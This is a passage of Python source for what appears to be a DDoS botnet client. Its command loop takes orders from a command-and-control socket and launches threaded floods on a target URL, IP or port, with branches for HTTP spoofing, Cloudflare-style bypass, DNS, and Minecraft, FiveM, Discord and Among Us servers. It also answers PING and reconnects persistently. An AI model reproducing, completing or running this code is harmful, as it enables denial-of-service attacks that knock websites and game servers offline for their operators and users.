                    url = args[1]
                    port = args[2]
                    secs = time.time() + int(args[3])
                    threads = int(args[4])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(CFB, url, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == ".HTTPIO":
                    url = args[1]
                    secs = int(args[2])
                    threads = int(args[3])
                    attackType = args[4]
                    t = threading.Thread(target=attack_wrapper(httpio, url, secs, threads, attackType), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == ".HTTPSPOOF":
                    url = args[1]
                    timer = time.time() + int(args[2])
                    threads = int(args[3])
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(httpSpoofAttack, url, timer), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.MINECRAFT':
                    ip = args[1]
                    port = args[2]
                    secs = args[3]
                    t = threading.Thread(target=attack_wrapper(attack_minecraft, ip, port, secs), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.FIVEM':
                    cfx_url = args[1]
                    secs = args[2]
                    t = threading.Thread(target=attack_wrapper(attack_fivem, cfx_url, secs), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.DNS':
                    ip = args[1]
                    port = args[2]
                    secs = args[3]
                    t = threading.Thread(target=attack_wrapper(attack_dns, ip, port, secs), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.DISCORD':
                    ip = args[1]
                    port = args[2]
                    secs = time.time() + int(args[3])
                    threads = int(args[4]) if len(args) > 4 else 10
                    for _ in range(threads):
                        t = threading.Thread(target=attack_wrapper(attack_discord, ip, port, secs), daemon=True)
                        current_attack_threads.append(t)
                        t.start()
                elif command == '.AMONGUS':
                    ip = args[1]
                    port = args[2]
                    secs = args[3]
                    t = threading.Thread(target=attack_wrapper(attack_amongus, ip, port, secs), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == '.FIVEM':
                    cfx_url = args[1]
                    secs = args[2]
                    t = threading.Thread(target=attack_wrapper(attack_fivem, cfx_url, secs), daemon=True)
                    current_attack_threads.append(t)
                    t.start()
                elif command == 'PING':
                    c2.send('PONG'.encode())
        except Exception as e:
            if c2:
                cleanup_socket(c2)
            time.sleep(RECONNECT_INTERVAL)  # Wait before retrying
        
if __name__ == '__main__':
    while True:
        try:
            main()
        except Exception:
            time.sleep(RECONNECT_INTERVAL)  # Wait before restarting main loop
